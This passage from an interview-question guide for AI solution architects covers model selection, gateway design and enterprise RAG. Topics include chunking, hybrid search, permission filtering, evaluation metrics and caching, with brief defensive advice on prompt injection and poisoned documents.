> - Needs **your documents or fresh facts** → **RAG**.
> - Needs **behavior change** (format, style) that prompts can't fix → **fine-tune**.
> - Otherwise → **prompt** first.
>
> Always start with the cheapest option and add others only if tests show a need.

**Q246.** How do you benchmark models on latency in a way that reflects real user experience?

<!-- answer -->
> **Answer:**
>
> - Use real prompts with real sizes.
> - Measure time to first token and total time, from the user's region.
> - Test under realistic load (concurrent users).
> - Report p50, p95, p99, not just averages.
> - Include streaming behavior.

**Q247.** Design a strategy for handling different providers' rate limits inside one gateway.

<!-- answer -->
> **Answer:**
>
> - Keep a rate limiter per provider (requests and tokens per minute).
> - Queue requests when near limits.
> - Route overflow to other providers or regions.
> - Show clear errors to apps when everything is full.
> - Monitor usage per provider.

**Q248.** How do you handle the fact that different models have different safety refusal boundaries?

<!-- answer -->
> **Answer:**
>
> - Test your use cases on each model, including borderline cases.
> - Write clear, legitimate context in system prompts.
> - Handle refusals gracefully (polite message, log it).
> - Route to another model only if allowed and safe.
> - Keep your own safety rules consistent across models.

**Q249.** Design an approach to detect silent model behavior changes in production.

<!-- answer -->
> **Answer:**
>
> - Pin model versions where possible.
> - Run a fixed set of test prompts daily and compare results.
> - Monitor output length, refusal rate, format errors, and judge scores.
> - Alert when anything changes beyond normal.

**Q250.** A customer insists on the "best model" for everything. Reframe the conversation architecturally.

<!-- answer -->
> **Answer:**
>
> - Explain: "best" depends on the task. The most powerful model is slower and costlier, and often not better for simple tasks.
> - Show test results: a cheaper model matches quality on simple tasks.
> - Propose a mix: top model for hard tasks, cheaper models for easy ones, with clear quality checks.

**Q251.** Design a multi-model system where outputs from two models are compared for high-stakes decisions.

<!-- answer -->
> **Answer:**
>
> - Send the same input to two different models.
> - If they agree → accept.
> - If they disagree → send to a human or a third check.
> - Use structured outputs to compare easily.
> - Costs double, so use only for high-stakes decisions.

**Q252.** How do you architect for models with vastly different context windows behind one interface?

<!-- answer -->
> **Answer:**
>
> - The gateway knows each model's context limit.
> - Count tokens before sending; if too large, route to a bigger-context model, or compress (summarize, fewer chunks).
> - Apps request "fit to model" behavior and get a warning when compression happened.

**Q253.** Design a caching strategy that works across multiple model providers.

<!-- answer -->
> **Answer:**
>
> - **Response cache** (your own): store answers by normalized request — works for any provider.
> - **Provider prompt caches:** use each provider's caching features; keep prompts stable.
> - Cache keys include the model name and version (answers differ between models).
> - Invalidate on document changes.

**Q254.** How do you handle model-specific features (caching, thinking, citations) inside a provider-agnostic layer?

<!-- answer -->
> **Answer:**
>
> - Expose features through optional fields (for example `cache: true`, `thinking: "high"`, `citations: true`).
> - Each provider adapter maps them to the real feature, or ignores them when not supported (and reports that).
> - A capabilities list per model tells apps what works where.

**Q255.** Design an internal "model catalog" service: what metadata does each entry carry?

<!-- answer -->
> **Answer:** Each entry includes:
>
> - Name, provider, version, release date.
> - Context window and output limit.
> - Price per token (input, output, cached).
> - Capabilities (tools, vision, structured output, caching).
> - Regions and data terms.
> - Approved uses and data classifications.
> - Eval scores and known issues.
> - Status (active, deprecated, retired) and owner.

**Q256.** What is your approach to a customer who wants only open-weight models for sovereignty reasons?

<!-- answer -->
> **Answer:**
>
> - Use open-weight models self-hosted in their own data centers or sovereign cloud.
> - Pick models with licenses that allow their use.
> - Build the full stack locally: serving (vLLM), RAG, monitoring.
> - Explain trade-offs: maybe lower quality and more operations work.
> - Test which open model meets their quality needs.

**Q257.** Design an evaluation that determines whether a reasoning model justifies 5x the cost.

<!-- answer -->
> **Answer:**
>
> - Run both models on your real tasks.
> - Measure accuracy difference and the cost of errors.
> - Formula: is (accuracy gain × value per correct answer) > extra cost?
> - Also consider latency effect on users.
> - Maybe use the reasoning model only for hard cases.

**Q258.** How would you architect for on-device or edge inference alongside cloud inference?

<!-- answer -->
> **Answer:**
>
> - Small models run on device (phone, laptop, edge box) for fast, private, offline tasks.
> - Cloud models handle complex tasks.
> - A router on the device decides local vs. cloud.
> - Sync models and updates to devices.
> - Handle offline mode gracefully.

**Q259.** Design a plan to reduce your model portfolio from 11 models to 3 without breaking teams.

<!-- answer -->
> **Answer:**
>
> 1. Inventory which teams use each of the 11 models and why.
> 2. Pick 3 that cover most needs (for example cheap, standard, advanced).
> 3. Run evals of each team's tasks on the 3.
> 4. Help teams migrate (prompt changes, tools).
> 5. Set deadlines and retire the others gradually.

**Q260.** Present a model strategy recommendation to an executive committee. What are your three slides?

<!-- answer -->
> **Answer:** Three slides:
>
> 1. **Recommendation:** our model portfolio (for example 3 models) and why — quality, cost, risk.
> 2. **Evidence:** test results on our tasks, cost comparison, and risk (lock-in, compliance).
> 3. **Plan:** rollout timeline, governance, costs, and how we'll review every 6 months.

---

[↑ Back to contents](#contents)

<a id="section-4"></a>

## Section 4 — RAG & Enterprise Knowledge (Q261–Q380)

### 4.1 Foundational (Q261–Q295)

**Q261.** Explain the full RAG pipeline from document ingestion to grounded answer.

<!-- answer -->
> **Answer:**
>
> 1. **Ingest:** collect documents from sources (SharePoint, PDFs, wikis).
> 2. **Parse and clean:** extract text, tables, and structure.
> 3. **Chunk:** split into small passages.
> 4. **Embed:** turn each chunk into a vector; store with metadata and permissions in an index.
> 5. **Query:** the user asks a question; it is embedded (and keyword-searched).
> 6. **Retrieve and rerank:** find the most relevant chunks the user is allowed to see.
> 7. **Generate:** send the question plus chunks to the LLM with instructions to answer only from them.
> 8. **Cite:** return the answer with links to the sources.

**Q262.** What problem does RAG solve that fine-tuning does not?

<!-- answer -->
> **Answer:** RAG gives the model **your current, private facts at question time**, with sources.
>
> Fine-tuning cannot do this well: it bakes knowledge into the model, which becomes outdated, is hard to update or delete, gives no citations, and cannot apply per-user permissions. RAG updates as soon as documents change.

**Q263.** What is chunking and why is chunk size a quality decision, not a technical one?

<!-- answer -->
> **Answer:** Chunk size decides what information the model sees. Too small, and an answer is split and loses context; too big, and search gets less precise and the model gets lots of irrelevant text. Because it directly changes answer quality, it should be chosen by **testing on real questions**, not just by technical defaults.

**Q264.** Explain fixed-size, recursive, semantic, and structure-aware chunking.

<!-- answer -->
> **Answer:**
>
> - **Fixed-size:** cut every N tokens. Simple, but cuts sentences.
> - **Recursive:** split by paragraphs, then sentences, until small enough. Good default.
> - **Semantic:** split where the topic changes. Better focus, more compute.
> - **Structure-aware:** follow headings, sections, tables, and code. Best for well-structured documents.

**Q265.** What is chunk overlap and what does too much overlap cost you?

<!-- answer -->
> **Answer:** Overlap repeats a bit of text between neighboring chunks so ideas that cross a boundary are not lost.
>
> Too much overlap costs: a bigger index (more storage and embedding cost), duplicate results in search, and wasted tokens when similar chunks are sent to the model. Typical overlap is about 10–15%.

**Q266.** Define embedding, vector, and cosine similarity in plain language.

<!-- answer -->
> **Answer:**
>
> - **Embedding:** turning text into a list of numbers that captures its meaning.
> - **Vector:** that list of numbers.
> - **Cosine similarity:** a score showing how close two vectors point in the same direction — a high score means similar meaning.

**Q267.** What is an ANN index and how does it differ from exact nearest-neighbor search?

<!-- answer -->
> **Answer:**
>
> - **Exact nearest-neighbor:** compares the query with every vector. Always correct but slow on large data.
> - **ANN (approximate nearest-neighbor) index:** a smart structure that checks only promising vectors. Much faster, with a small chance of missing a few best matches.

**Q268.** Compare HNSW and IVF-PQ indexes.

<!-- answer -->
> **Answer:**
>
> - **HNSW:** a graph of neighbors. Very fast and accurate, but uses lots of memory.
> - **IVF-PQ:** groups vectors into clusters and compresses them. Uses much less memory, but is less accurate.
>
> Use HNSW for most active data; IVF-PQ for very large collections where memory cost matters.

**Q269.** What is hybrid search and why does it usually beat pure vector search?

<!-- answer -->
> **Answer:** Hybrid search runs **keyword search** (like BM25) and **vector search** together and merges the results.
>
> It usually wins because keyword search catches exact terms (names, codes, IDs) that vectors miss, and vector search catches meaning and synonyms that keywords miss.

**Q270.** Explain BM25 and why keyword search still matters.

<!-- answer -->
> **Answer:** BM25 is a classic keyword ranking method. It scores documents by how often query words appear, gives more weight to rare words, and adjusts for document length.
>
> It still matters because users search for exact things — product codes, error messages, names — and embeddings are weak at exact matching.

**Q271.** What is a reranker and where does it sit in the pipeline?

<!-- answer -->
> **Answer:** A reranker re-scores the top search results by reading each one **together with the question**, which is more accurate than the first search.
>
> It sits **after retrieval and before the LLM**: retrieve ~50–100 candidates → rerank → send the best 5–10 to the model.

**Q272.** Define recall@k and precision@k for retrieval.

<!-- answer -->
> **Answer:**
>
> - **Recall@k:** of all the relevant documents, how many appear in the top k results? ("Did we find it?")
> - **Precision@k:** of the top k results, how many are relevant? ("How much junk did we include?")
>
> For RAG, recall@k is usually most important — the model cannot use what it does not get.

**Q273.** What is Mean Reciprocal Rank and when do you use it?

<!-- answer -->
> **Answer:** **MRR (Mean Reciprocal Rank):** for each query, take 1 ÷ (position of the first correct result), then average. First place = 1, second = 0.5, third = 0.33.
>
> Use it when users (or the model) mainly need **one** correct result, and you care how high it ranks.

**Q274.** Explain the difference between retrieval failure and generation failure.

<!-- answer -->
> **Answer:**
>
> - **Retrieval failure:** the right information was not found or not sent to the model.
> - **Generation failure:** the right information was in the context, but the model answered wrongly (ignored it, misread it, or added made-up details).
>
> Check the retrieved chunks to tell them apart: if the answer is in them, it's a generation problem.

**Q275.** What is metadata filtering and why is it essential in enterprise RAG?

<!-- answer -->
> **Answer:** Metadata filtering limits search to documents with certain properties (department, date, region, document type, permissions).
>
> It is essential in enterprise RAG because it enforces **who can see what**, keeps answers current (date filters), and improves relevance (only the right document types).

**Q276.** Define document-level vs. chunk-level permissions.

<!-- answer -->
> **Answer:**
>
> - **Document-level permissions:** access is decided for the whole document; all its chunks share the same rule.
> - **Chunk-level permissions:** different parts of a document can have different access (for example a restricted section).
>
> Most systems use document-level; chunk-level is needed when documents mix sensitive and public sections.

**Q277.** What is query rewriting and why does it help?

<!-- answer -->
> **Answer:** Query rewriting changes the user's question into a better search query — for example fixing typos, adding context from the chat ("what about the second one?" → full question), or expanding acronyms.
>
> It helps because users write short, vague, or conversational questions that do not match how documents are written.

**Q278.** Explain HyDE (hypothetical document embeddings).

<!-- answer -->
> **Answer:** **HyDE:** ask an LLM to write a **fake (hypothetical) answer** to the question, then embed that answer and search with it.
>
> Why it helps: an answer looks more like a real document than a short question does, so it finds similar real documents better. It costs one extra LLM call.

**Q279.** What is multi-query retrieval?

<!-- answer -->
> **Answer:** Multi-query retrieval: an LLM writes several versions of the user's question, you search with each, and merge the results.
>
> It improves recall when questions can be worded in many ways, at the cost of extra calls and latency.

**Q280.** Define contextual retrieval and the problem it solves.

<!-- answer -->
> **Answer:** Contextual retrieval adds a short summary of where a chunk comes from (document title, section, topic) **to the chunk before embedding**.
>
> It solves the problem that chunks lose meaning on their own — "it increased by 5%" becomes understandable when the chunk also says "Acme Q3 2025 revenue report."

**Q281.** What is a parent-child (small-to-big) chunking strategy?

<!-- answer -->
> **Answer:** Search uses **small chunks** (precise matching), but when one is found, the system sends its **bigger parent** (the whole section or page) to the model.
>
> You get precise search **and** enough context for good answers.

**Q282.** Explain graph RAG and when it outperforms vector RAG.

<!-- answer -->
> **Answer:** Graph RAG builds a **knowledge graph** of entities (people, products, companies) and their relationships, and retrieves using those links.
>
> It beats vector RAG for questions about **connections** ("Which suppliers of product X also supply competitor Y?") and broad summaries across many documents.

**Q283.** What is an agentic RAG pattern?

<!-- answer -->
> **Answer:** Agentic RAG lets an **agent decide how to search**: it can rewrite queries, search several times, use different sources or tools, check results, and stop when it has enough evidence.
>
> It's better for complex, multi-step questions but slower and more costly than one-shot RAG.

**Q284.** Define "lost in the middle" and its implications for context assembly.

<!-- answer -->
> **Answer:** Models pay most attention to the **beginning and end** of long prompts and can miss information in the middle.
>
> So: send fewer, better chunks; put the most relevant ones at the start (or end); and keep instructions and the question clearly placed.

**Q285.** What is a grounding score and how would you compute one?

<!-- answer -->
> **Answer:** A grounding score measures how much of the answer is supported by the retrieved sources.
>
> Compute it: split the answer into claims, check each claim against the sources (with an NLI model or LLM judge), and score = supported claims ÷ total claims.

**Q286.** Explain citation generation and why span-level citations are harder than document-level.

<!-- answer -->
> **Answer:** Citation generation links parts of the answer to their sources.
>
> - **Document-level:** "this came from Policy.pdf" — easy.
> - **Span-level:** "this sentence came from page 4, paragraph 2" — harder, because you need exact positions kept from ingestion and must check that the exact text really supports the sentence.

**Q287.** What is a knowledge cutoff and how does RAG interact with it?

<!-- answer -->
> **Answer:** A **knowledge cutoff** is the date after which the model learned nothing new.
>
> RAG gets around it by giving the model current documents at question time — but you must tell the model to trust the documents over its own memory when they disagree.

**Q288.** Define freshness SLA for a knowledge base.

<!-- answer -->
> **Answer:** A freshness SLA is a promise of **how quickly changes in source systems appear in answers** — for example "within 15 minutes for pricing, within 24 hours for policies." You measure and alert on it.

**Q289.** What is incremental indexing vs. full reindexing?

<!-- answer -->
> **Answer:**
>
> - **Incremental indexing:** update only new, changed, or deleted documents. Fast and cheap.
> - **Full reindexing:** rebuild the whole index from scratch. Needed after big changes (new embedding model or chunking), but slow and costly.

**Q290.** Explain the difference between a vector database and a vector index in an existing database.

<!-- answer -->
> **Answer:**
>
> - **Vector database:** a system built specially for vector search (Pinecone, Weaviate, Qdrant, Milvus). Strong scale and vector features.
> - **Vector index in an existing database:** vector search added to a database you already use (Postgres + pgvector, Elasticsearch, OpenSearch). Simpler to operate, keeps data together.

**Q291.** What is a semantic cache and how does it differ from an exact-match cache?

<!-- answer -->
> **Answer:**
>
> - **Exact-match cache:** reuse an answer only for the exact same request text.
> - **Semantic cache:** reuse an answer for a **similar-meaning** request (using embeddings and a similarity threshold).
>
> Semantic caches hit more often but risk giving an answer to a question that is slightly different.

**Q292.** Define the role of an ETL/ELT pipeline in RAG.

<!-- answer -->
> **Answer:** The ETL/ELT pipeline **extracts** documents from sources, **transforms** them (parse, clean, chunk, enrich, embed), and **loads** them into the index. It keeps the knowledge base complete, clean, and up to date.

**Q293.** What is OCR's role in enterprise RAG and where does it break?

<!-- answer -->
> **Answer:** OCR turns scanned images and PDFs into text so they can be searched.
>
> It breaks on: poor scan quality, handwriting, complex layouts (columns, tables), stamps and signatures, and unusual fonts or languages. Errors in OCR text lead to bad search and wrong answers — check OCR confidence and review low-quality files.

**Q294.** Explain table extraction challenges in PDF-heavy corpora.

<!-- answer -->
> **Answer:**
>
> - Tables lose their structure when turned into plain text (rows and columns get mixed).
> - Headers get separated from data when chunked.
> - Merged cells and multi-page tables are hard to read.
> - Scanned tables need OCR plus layout detection.
>
> Fix: use layout-aware parsers, convert tables to Markdown/HTML, and keep headers with each chunk.

**Q295.** What is the difference between a document store and a vector store in a RAG architecture?

<!-- answer -->
> **Answer:**
>
> - **Document store:** keeps the full original documents and metadata (the source of truth).
> - **Vector store:** keeps embeddings of chunks for fast similarity search, with IDs pointing back to the documents.
>
> Search finds IDs in the vector store; the full text comes from the document store.

### 4.2 Intermediate (Q296–Q340)

**Q296.** Design a RAG architecture for 10 million documents across 6 source systems.

<!-- answer -->
> **Answer:**
>
> - **Connectors** for the 6 sources with change events or incremental sync, reading content and permissions.
> - **Pipeline:** queue-based parsing (OCR where needed), structure-aware chunking, enrichment, embedding.
> - **Index:** hybrid search (vector + keyword) with metadata and ACLs, sharded and replicated.
> - **Query path:** auth → permission filter → hybrid search → rerank → LLM with citations.
> - **Ops:** freshness monitoring, evaluation, caching, and cost tracking.

**Q297.** How do you enforce per-user document-level access control at retrieval time?

<!-- answer -->
> **Answer:**
>
> - Store allowed users/groups with every chunk during ingestion.
> - At query time, get the user's identity and groups from the identity provider.
> - Add a **filter** in the search query so only allowed chunks are returned (the server adds it, not the model).
> - Keep permissions synced; for sensitive data, double-check access with the source before showing.

**Q298.** Design the chunking strategy for legal contracts with nested clauses.

<!-- answer -->
> **Answer:**
>
> - Chunk by **clause**, keeping the clause number and parent headings (for example "Section 5 > 5.2 > 5.2(a)").
> - Keep definitions in a glossary and attach them to chunks that use defined terms.
> - Link cross-references so referenced clauses can be fetched too.
> - Use parent-child retrieval to send the full clause context.

**Q299.** Design the chunking strategy for API documentation with code samples.

<!-- answer -->
> **Answer:**
>
> - Chunk by **endpoint or section** (one endpoint's description, parameters, and example together).
> - Keep code samples **whole** with their explanation — never cut code in half.
> - Add metadata: API name, version, language, endpoint path.
> - Use keyword search for exact function and parameter names.

**Q300.** How do you handle tables and charts inside PDFs in a RAG pipeline?

<!-- answer -->
> **Answer:**
>
> - Use layout-aware parsing to find tables and charts.
> - Convert tables to Markdown/HTML with headers kept.
> - For charts, extract the underlying data if available, or use a vision model to describe the chart.
> - Store captions and titles with them.
> - Index both the table text and a short summary.

**Q301.** What is your approach to deduplicating near-identical documents across systems?

<!-- answer -->
> **Answer:**
>
> - Exact duplicates: compare content hashes.
> - Near duplicates: use MinHash/SimHash or embedding similarity.
> - Group copies and keep one canonical version (newest or from the official system).
> - Keep links to the other copies (for permissions and references).

**Q302.** Design a re-indexing strategy that doesn't take the system offline.

<!-- answer -->
> **Answer:**
>
> - Build the new index next to the current one.
> - Keep updates flowing to both (or replay updates) during the build.
> - Test the new index.
> - Switch with an alias or config change.
> - Keep the old one for quick rollback.

**Q303.** How do you evaluate a RAG system end to end — what are the metrics at each stage?

<!-- answer -->
> **Answer:**
>
> - **Ingestion:** parse success rate, coverage of documents.
> - **Retrieval:** recall@k, MRR/nDCG.
> - **Reranking:** improvement in ranking metrics.
> - **Generation:** correctness, groundedness (faithfulness), answer relevance, citation accuracy.
> - **End to end:** user feedback, task success, latency, and cost.

**Q304.** Design a golden dataset for RAG evaluation. How many examples and how do you source them?

<!-- answer -->
> **Answer:**
>
> - Start with **200–500** questions; grow over time.
> - Sources: real user questions (anonymized), questions written by subject experts, and past failures.
> - Each item: question, correct answer, and the source passages.
> - Include easy, hard, multi-document, and unanswerable questions.
> - Have experts review and version the dataset.

**Q305.** How do you diagnose whether a bad answer came from retrieval or generation?

<!-- answer -->
> **Answer:**
>
> - Look at the retrieved chunks for that question.
> - If the right information is **not** there → retrieval problem.
> - If it **is** there but the answer is wrong → generation problem.
> - Test generation alone by giving the model the correct chunks.

**Q306.** Design an approach to handle queries the knowledge base cannot answer.

<!-- answer -->
> **Answer:**
>
> - Detect low evidence: low retrieval/rerank scores or the model says the sources don't cover it.
> - Respond honestly: "I couldn't find this in our documents."
> - Suggest next steps: related documents, who to contact, how to rephrase.
> - Log these gaps to add missing content.

**Q307.** How would you architect multi-hop question answering?

<!-- answer -->
> **Answer:**
>
> - Break the question into steps (sub-questions).
> - Retrieve for the first step, use its answer to form the next query, and repeat.
> - An agentic loop or a planner manages the steps.
> - Combine the findings into a final answer with citations for each step.

**Q308.** Design a RAG system for a knowledge base that changes 5,000 times per day.

<!-- answer -->
> **Answer:**
>
> - Event-driven updates (webhooks or change data capture) instead of nightly batch.
> - Queue-based pipeline that only re-processes changed documents.
> - Upserts and deletes in the index in near real time.
> - Answer caches invalidated when documents change.
> - Monitor update lag.

**Q309.** What is your approach to handling conflicting information across two source systems?

<!-- answer -->
> **Answer:**
>
> - Decide a **source priority** rule (for example HR system beats wiki).
> - Prefer newer and official versions.
> - If still unclear, show both with dates and sources, and say they conflict.
> - Report conflicts to the content owners to fix.

**Q310.** Design a strategy for versioned documents where users may need the version as of a past date.

<!-- answer -->
> **Answer:**
>
> - Keep every version with `valid_from` and `valid_to` dates.
> - By default search only current versions.
> - If the user asks about a past date, filter to versions valid then.
> - Show the version and date in citations.

**Q311.** How do you handle multilingual corpora — translate, multilingual embeddings, or per-language indexes?

<!-- answer -->
> **Answer:**
>
> - **Multilingual embeddings:** one index; works across languages. Usually the best default.
> - **Translate everything:** costly and may lose meaning.
> - **Per-language indexes:** good for strong keyword search per language.
>
> Common approach: multilingual embeddings plus per-language keyword search, and answer in the user's language.

**Q312.** Design a hybrid search implementation and explain how you'd tune the fusion weights.

<!-- answer -->
> **Answer:**
>
> - Run BM25 and vector search in parallel.
> - Merge with **Reciprocal Rank Fusion** (based on rank positions), optionally with weights.
> - Tune weights and the RRF constant on a labeled test set that looks like real queries.
> - Re-tune when the data or query mix changes.

**Q313.** How do you decide top-k, and how would you make it adaptive?

<!-- answer -->
> **Answer:**
>
> - Measure recall at different k on your test set; pick the k where recall stops improving.
> - Then pick how many to send to the LLM (after reranking) by testing answer quality.
> - **Adaptive:** send fewer chunks when the top results are clearly strong, more when scores are close or the question is broad.

**Q314.** Design a context assembly strategy that respects a token budget across retrieved chunks and history.

<!-- answer -->
> **Answer:**
>
> - Reserve tokens for: system prompt, the question, and the answer.
> - Split the rest between history (recent turns + summary) and retrieved chunks.
> - Add chunks in order of rerank score until the budget is used.
> - Remove duplicates and trim long chunks.

**Q315.** How do you handle a corpus where 60% of documents are outdated but not deleted?

<!-- answer -->
> **Answer:**
>
> - Add dates and status to documents.
> - Boost recent documents; filter out superseded ones.
> - Mark outdated documents clearly or exclude them by default.
> - Work with owners to archive or update old content.
> - Show document dates in answers.

**Q316.** Design an approach for RAG over structured data (SQL databases) rather than documents.

<!-- answer -->
> **Answer:**
>
> - Don't embed tables row by row. Instead, let the LLM **generate SQL** (or call fixed query tools) against the database.
> - Provide a clear schema description or a semantic layer.
> - Run queries with the user's permissions and limits.
> - The LLM explains the results.

**Q317.** When would you use text-to-SQL instead of vector retrieval, and what are its failure modes?

<!-- answer -->
> **Answer:** Use text-to-SQL when the question needs **exact numbers, filters, or totals** ("sales by region last quarter").
>
> Failure modes: wrong joins or filters, misunderstood column meanings, slow or huge queries, and security risks. Use a semantic layer, read-only access, validation, and show the query to the user.

**Q318.** Design an architecture combining structured and unstructured retrieval in one answer.

<!-- answer -->
> **Answer:**
>
> - A router decides which sources the question needs.
> - Run text-to-SQL (or data tools) for numbers and vector search for documents in parallel.
> - Combine both in the prompt with clear labels.
> - The answer cites both the data source and the documents.

**Q319.** How do you architect RAG when the source of truth is a live API rather than a document store?

<!-- answer -->
> **Answer:**
>
> - Use **tools** that call the live API at question time instead of indexing the data.
> - Cache results briefly if the data allows.
> - Handle API errors and timeouts.
> - Use the user's permissions when calling the API.

**Q320.** Design the ingestion pipeline for SharePoint, Confluence, and Google Drive with permission sync.

<!-- answer -->
> **Answer:**
>
> - One connector per system using official APIs (Microsoft Graph, Confluence API, Drive API).
> - Read content **and** permissions (users and groups).
> - Use change feeds/webhooks for updates and permission changes.
> - Map all identities to the company identity provider.
> - Store permissions with every chunk; run regular full permission syncs as a backup.

**Q321.** How do you keep vector store permissions in sync when a user changes roles?

<!-- answer -->
> **Answer:**
>
> - Store **group IDs** on chunks, not individual users, so role changes only update group membership.
> - At query time, read the user's current groups from the identity provider.
> - Then role changes take effect immediately without re-indexing.

**Q322.** Design a strategy for handling deleted source documents and their embeddings.

<!-- answer -->
> **Answer:**
>
> - Listen for delete events (or detect deletions with regular comparisons).
> - Delete the related chunks and vectors quickly.
> - Clear caches that used them.
> - Check at query time that documents still exist.

**Q323.** What is your approach to embedding model upgrades that require full reindexing?

<!-- answer -->
> **Answer:**
>
> - Build a new index with the new embedding model in the background.
> - Send new updates to both indexes during migration.
> - Test quality on your eval set.
> - Switch traffic gradually; keep the old index for rollback.
> - Plan for cost and time of re-embedding.

**Q324.** Design an evaluation that catches retrieval regressions in CI.

<!-- answer -->
> **Answer:**
>
> - Keep a test set of queries with known relevant documents.
> - Run retrieval in CI on every change (chunking, embeddings, filters).
> - Compute recall@k and MRR; fail the build if they drop beyond a threshold.

**Q325.** How would you build a feedback loop from user thumbs-down to retrieval improvement?

<!-- answer -->
> **Answer:**
>
> - Save each thumbs-down with the question, retrieved chunks, and answer.
> - Classify the cause (retrieval miss, bad content, generation error).
> - Fix retrieval issues: add missing content, tune chunking, add synonyms, improve ranking.
> - Add the case to the test set.

**Q326.** Design a chunk enrichment pipeline: what metadata do you add and how?

<!-- answer -->
> **Answer:** Add metadata like: title, section heading, source system, URL, author/owner, created and updated dates, document type, language, department, permissions, and tags/topics (from an LLM classifier).
>
> Add it through parsing (structure), source APIs (dates, owners), and an LLM enrichment step with validation.

**Q327.** How do you handle very long documents where the answer requires the whole document?

<!-- answer -->
> **Answer:**
>
> - If it fits, use a long-context model to read the whole document.
> - Otherwise use map-reduce: process each section, then combine.
> - Cache the document in the prompt (prompt caching) if many questions are asked.

**Q328.** Design a summarization-index tier for a corpus that is too large for direct retrieval.

<!-- answer -->
> **Answer:**
>
> - Create summaries at several levels: chunk → section → document → collection.
> - Index the summaries.
> - Broad questions search summaries first, then drill down to details.
> - This reduces how much text needs to be searched and read.

**Q329.** What is your approach to reducing the cost of a RAG system that retrieves 20 chunks per query?

<!-- answer -->
> **Answer:**
>
> - Rerank and send fewer chunks (for example 5 instead of 20).
> - Trim chunks and remove duplicates.
> - Use prompt caching for stable parts.
> - Use a cheaper model for simple questions.
> - Cache answers for common questions.

**Q330.** Design an approach where retrieval quality differs by document type.

<!-- answer -->
> **Answer:**
>
> - Measure retrieval quality per document type.
> - Use different chunking per type (tables, slides, code, policies).
> - Boost or route by type based on the question.
> - Fix the weakest types first.

**Q331.** How do you architect RAG for a customer with 400 SharePoint sites and inconsistent metadata?

<!-- answer -->
> **Answer:**
>
> - Connect all 400 sites with a Graph connector and read permissions.
> - Use LLM enrichment to add missing metadata (type, topic, owner, date).
> - Score data quality per site; fix the worst sites with their owners.
> - Start with the most-used sites.

**Q332.** Design a system that tells the user when its answer is low-confidence.

<!-- answer -->
> **Answer:**
>
> - Compute confidence from: retrieval scores, how many sources agree, groundedness checks, and model self-assessment.
> - Show a clear label like "Low confidence — please verify" with the sources.
> - Suggest asking an expert for low-confidence answers.

**Q333.** How do you prevent prompt injection through retrieved documents?

<!-- answer -->
> **Answer:**
>
> - Treat retrieved text as **data**, wrapped in tags, with instructions not to follow commands inside it.
> - Scan documents for injection at ingestion.
> - Limit tools and permissions; require approval for risky actions.
> - Filter outputs (links, data leaks).

**Q334.** Design a strategy to detect and handle poisoned or adversarial content in the corpus.

<!-- answer -->
> **Answer:**
>
> - Only ingest from trusted, approved sources.
> - Scan for injection patterns, hidden text, and unusual content.
> - Track who added each document.
> - Monitor for odd answers linked to specific documents.
> - Quarantine and remove bad content fast.

**Q335.** How would you architect a RAG system that must cite regulatory sources exactly?

<!-- answer -->
> **Answer:**
>
> - Index regulations with exact section numbers and versions.
> - Require citations for every claim; use quotes of the exact text.
> - Verify that quoted text matches the source exactly.
> - Block answers with missing or unverified citations.

**Q336.** Design the caching layers for a RAG system and where each one sits.

<!-- answer -->
> **Answer:**
>
> - **Embedding cache:** for repeated queries (saves embedding calls).
> - **Retrieval cache:** search results for popular queries (short TTL).
> - **Prompt cache (provider):** for stable system prompts.
> - **Answer/semantic cache:** full answers for repeated questions, scoped by permissions and invalidated on document changes.

**Q337.** How do you handle queries that are conversational follow-ups requiring prior turn context?

<!-- answer -->
> **Answer:**
>
> - Rewrite the follow-up into a standalone question using the chat history (for example "What about Germany?" → "What is the parental leave policy in Germany?").
> - Search with the rewritten question.
> - Include a short history summary in the prompt.

**Q338.** Design a retrieval strategy for a corpus with heavy acronym and jargon usage.

<!-- answer -->
> **Answer:**
>
> - Keep an acronym/jargon dictionary.
> - Expand queries with full forms and synonyms.
> - Use hybrid search for exact terms.
> - Add definitions to chunk metadata.
> - Consider fine-tuning embeddings on domain pairs if needed.

**Q339.** How would you architect RAG for a customer with 200TB of data where only 2% is ever queried?

<!-- answer -->
> **Answer:**
>
> - Do not embed everything at first.
> - Index metadata and keyword search for all data cheaply.
> - Fully embed the most-used 2% (hot data).
> - Embed other data **on demand** when it is accessed, and cache it.
> - Use cheaper storage tiers for cold data.

**Q340.** Design an approach for retrieval over images and diagrams.

<!-- answer -->
> **Answer:**
>
> - Use a vision model to describe images and diagrams in text (captions, labels).
> - Or use image embeddings (multimodal) for image search.
> - Store the descriptions with links to the original images.
> - Return the image with the answer.

### 4.3 Advanced / Scenario (Q341–Q380)

**Q341.** Users say the assistant "makes things up." Walk through your diagnostic sequence.

<!-- answer -->
> **Answer:**
>
> 1. Collect examples of "made up" answers.
> 2. Check retrieved chunks: was the right info found? (retrieval)
> 3. If yes, was it ignored or misread? (generation)
> 4. Check prompts: does it force answering even without evidence?
> 5. Check for outdated or conflicting documents.
> 6. Fix: better retrieval, strict grounding prompts, citations, "I don't know" path, groundedness checks.

**Q342.** Retrieval recall is 94% but answer quality is poor. What is happening and how do you fix it?

<!-- answer -->
> **Answer:** The right chunks are found, but the answer is still bad. Likely causes:
>
> - Too many chunks, so the right one is buried (lost in the middle).
> - The prompt does not tell the model to use the sources well.
> - Chunks lack context (cut mid-sentence).
> - The model is too weak for the task.
>
> Fix: rerank and send fewer chunks, better prompts with citations, better chunking, or a stronger model.

**Q343.** A pilot worked on 500 documents and fails on 500,000. Explain what broke and redesign.

<!-- answer -->
> **Answer:** What broke: search precision (more similar but wrong documents), duplicates, more outdated documents, permissions, latency, and cost. Small pilots hide these problems.
>
> Redesign: hybrid search + reranking, metadata filters, deduplication, freshness rules, permission-aware filters, sharding, caching, and a real evaluation set.

**Q344.** Design a RAG architecture with a 300ms retrieval budget and a 2s total latency budget.

<!-- answer -->
> **Answer:**
>
> - **Retrieval (300ms):** parallel BM25 + vector search (~80ms), fast reranker on fewer candidates (~150ms), cached embeddings.
> - **Generation (~1.7s):** fast model, short prompt with prompt caching, stream the answer, limit output length.
> - Measure each step with tracing.

**Q345.** A customer's vector DB costs more than their model spend. Redesign the economics.

<!-- answer -->
> **Answer:**
>
> - Quantize vectors (int8 or binary) to cut memory.
> - Use smaller embedding dimensions.
> - Remove duplicates and old documents.
> - Move rarely used data to cheaper tiers.
> - Consider an existing database (pgvector/OpenSearch) instead of an expensive service.
> - Right-size replicas.

**Q346.** Design a RAG system where different business units cannot see each other's documents but share an index.

<!-- answer -->
> **Answer:**
>
> - Every chunk has a `business_unit` (and permission) field.
> - The server always adds a filter for the user's business unit.
> - Use separate namespaces/partitions if possible for stronger isolation.
